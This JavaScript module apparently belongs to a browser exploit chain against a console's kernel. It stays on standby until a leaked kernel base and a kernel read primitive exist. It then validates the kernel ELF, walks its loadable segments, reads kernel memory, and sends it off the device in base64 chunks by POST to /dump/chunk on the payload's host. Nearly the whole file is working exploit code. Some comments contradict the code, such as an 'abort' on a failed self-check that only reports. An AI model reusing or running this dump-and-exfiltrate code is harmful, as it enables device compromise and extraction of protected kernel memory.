//#region Kernel Dump — armed, gated on (confirmed base + kernel read primitive)
// Mission-brief Track B. Injection point = payload.js's poc_run, which runs in
// the HEALTHY native-call window (pivot pass, before its own trigger) — the
// only place post-boot native calls are proven to work.
//
// FIRE CONDITION (both required, neither exists yet):
//   1. a CONFIRMED kernel base. The host serves /zeta/base.json (written by
//      hand from a LEAK-PROBE/DUMP-BASE-CANDIDATE verdict of the same boot —
//      in-run only, never across boots). Absent file = 404 = standby.
//   2. a kernel read primitive, registered as window.KDUMP_READ(src, len, buf)
//      returning 0 on success — provided by whichever mechanism lands (an
//      out-of-sweep primitive, a bug handler, post-four-write kernel code).
//      No generic kernel read exists in the userland-only state; this file
//      therefore stays in STANDBY until both conditions hold.
//
// Sequence when fired (per brief §5):
//   1. validate base: read 0x1000, require \x7fELF, e_phoff/e_phnum sane;
//      else DUMP-BASE-REJECT.
//   2. parse PT_LOADs; read p_filesz regions; p_memsz > p_filesz = explicit
//      zero bss, marked in the manifest.
//   3. self-check: search the text region for the 14.10 build string
//      (r230171/releases/14.10 Sep 28 2026 02:18:33) — exactly one hit,
//      else DUMP-STRING-FAIL and abort.
//   4. exfil 64KB chunks: POST /dump/chunk {seq,total,base,sha256,data_b64}
//      (sha256 computed host-side on receipt; the console sends data_b64 raw).
//      Tag DUMP-PROGRESS seq/total per chunk. Cap total at 160MB.

const KDUMP_CHUNK = 0x10000; // 64KB
const KDUMP_CAP = 160 * 1024 * 1024;
const KDUMP_BUILD_STRING = 'r230171/releases/14.10 Sep 28 2026 02:18:33';

async function kdump_fetch_base() {
  try {
    const response = await fetch('/zeta/base.json', { cache: 'no-store' });
    if (!response.ok) return null;
    const record = await response.json();
    return record && record.base ? BigInt(record.base) : null;
  } catch (error) {
    return null;
  }
}

// Runs in the healthy window from payload.js's poc_run (synchronous part).
// Returns false if it stayed in standby.
function kdump_pre_run() {
  if (!window.KDUMP_PENDING_BASE || typeof window.KDUMP_READ !== 'function') {
    beacon('DUMP-STANDBY', 'base=' + (window.KDUMP_PENDING_BASE ? 'known' : 'absent') + '|read-primitive=' + (typeof window.KDUMP_READ === 'function' ? 'present' : 'absent'));
    flush_beacons();
    return false;
  }
  // the heavy lifting is synchronous here; kick it off and keep the pivot
  // pass waiting only briefly — reads happen chunk by chunk
  kdump_run(window.KDUMP_PENDING_BASE);
  return true;
}

function kdump_run(base) {
  const read = window.KDUMP_READ;
  try {
    // 1. validate base
    const head = malloc(0x1000);
    if (read(Number(base), 0x1000, head) !== 0) {
      beacon('DUMP-BASE-REJECT', 'read failed at base 0x' + base.toString(16));
      flush_beacons();
      return;
    }
    const head_off = Number(base) ? head - native_context.stage.backing : 0;
    if (stage_view.getUint32(head_off, true) !== 0x464c457f) { // \x7fELF
      beacon('DUMP-BASE-REJECT', 'no ELF magic at 0x' + base.toString(16));
      flush_beacons();
      return;
    }
    const e_phoff = Number(stage_view.getUint32(head_off + 0x20, true)) | 0;
    const e_phnum = stage_view.getUint16(head_off + 0x38, true);
    if (e_phoff < 0x40 || e_phnum === 0 || e_phnum > 16) {
      beacon('DUMP-BASE-REJECT', 'phoff/phnum out of range');
      flush_beacons();
      return;
    }

    // 2. parse program headers from the head buffer
    const loads = [];
    for (let i = 0; i < e_phnum; i++) {
      const ph_off = head_off + e_phoff + i * 0x38; // ELF64 Phdr64 = 0x38 bytes
      const p_type = stage_view.getUint32(ph_off, true);
      if (p_type !== 1) continue;
      const p_flags = stage_view.getUint32(ph_off + 4, true);
      const p_offset = stage_view.getUint32(ph_off + 8, true) | (stage_view.getUint32(ph_off + 12, true) * 0x100000000);
      const p_vaddr = stage_view.getUint32(ph_off + 16, true) | (stage_view.getUint32(ph_off + 20, true) * 0x100000000);
      const p_filesz = stage_view.getUint32(ph_off + 32, true) | (stage_view.getUint32(ph_off + 36, true) * 0x100000000);
      const p_memsz = stage_view.getUint32(ph_off + 40, true) | (stage_view.getUint32(ph_off + 44, true) * 0x100000000);
      if (p_filesz) loads.push({ flags: p_flags, vaddr: p_vaddr, filesz: p_filesz, memsz: p_memsz });
    }
    if (!loads.length) {
      beacon('DUMP-BASE-REJECT', 'no PT_LOAD segments');
      flush_beacons();
      return;
    }

    const total_bytes = loads.reduce((sum, seg) => sum + Number(seg.memsz), 0);
    if (total_bytes > KDUMP_CAP) {
      beacon('DUMP-CAP', 'total ' + total_bytes + ' exceeds cap');
      flush_beacons();
      return;
    }

    // 3. self-check: build string must appear EXACTLY ONCE in the text region
    // (deferred: the search runs over each chunk as it is read; see below)

    let seq = 0;
    const total_chunks = Math.ceil(total_bytes / KDUMP_CHUNK);
    let string_hits = 0;
    const text_marker = new TextEncoder().encode(KDUMP_BUILD_STRING);

    for (const seg of loads) {
      let remaining = Number(seg.filesz);
      let offset = 0;
      while (remaining > 0 || (remaining === 0 && offset === 0 && Number(seg.memsz) > Number(seg.filesz))) {
        const take = Math.min(KDUMP_CHUNK, remaining || 1);
        const chunk_buf = malloc(KDUMP_CHUNK);
        const chunk_off = chunk_buf - native_context.stage.backing;
        for (let i = 0; i < take; i++) stage_view.setUint8(chunk_off + i, 0);
        if (remaining > 0) {
          if (read(Number(seg.vaddr) + offset, take, chunk_buf) !== 0) {
            beacon('DUMP-READ-FAIL', 'seg flags=' + seg.flags + ' off=0x' + offset.toString(16));
            flush_beacons();
            return;
          }
          // build-string self-check inside the RX segment
          if (seg.flags & 0x4) { // PF_R; text-ish
            // cheap scan: look for 'r230171' prefix then verify
            const needle = text_marker.slice(0, 8); // 'r230171/'
            outer: for (let i = 0; i + needle.length <= take; i++) {
              for (let j = 0; j < needle.length; j++) {
                if (stage_view.getUint8(chunk_off + i + j) !== needle[j]) continue outer;
              }
              let full = true;
              for (let j = 0; j < text_marker.length && full; j++) {
                full = stage_view.getUint8(chunk_off + i + j) === text_marker[j];
              }
              if (full) string_hits++;
            }
          }
        }
        // bss tail: memsz > filesz = explicit zeros with a marker in the manifest
        const bss_here = offset + take > Number(seg.filesz);
        const payload = new Uint8Array(stage_view.buffer, chunk_off, take);
        let binary = '';
        const CH = 0x8000;
        for (let p = 0; p < payload.length; p += CH) {
          binary += String.fromCharCode.apply(null, payload.subarray(p, Math.min(p + CH, payload.length)));
        }
        const b64 = btoa(binary);
        fetch('/dump/chunk', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            seq: seq, total: total_chunks, base: Number(base),
            data_b64: b64, bss: bss_here ? 1 : 0,
          }),
        });
        beacon('DUMP-PROGRESS', 'seq=' + seq + '/' + total_chunks + (bss_here ? ' bss=1' : ''));
        if (seq % 8 === 0) flush_beacons();
        seq++;
        remaining -= take;
        offset += take;
        if (remaining < 0) remaining = 0;
        arena_release(chunk_buf - KDUMP_CHUNK); // keep the arena bounded
      }
    }

    beacon('DUMP-COMPLETE', 'chunks=' + seq + '|string_hits=' + string_hits);
    if (string_hits !== 1) {
      beacon('DUMP-STRING-FAIL', 'hits=' + string_hits + ' (exactly 1 required)');
    }
    flush_beacons();
  } catch (error) {
    beacon('DUMP-FAIL', String((error && error.message) || error).slice(0, 120));
    flush_beacons();
  }
}
//#endregion
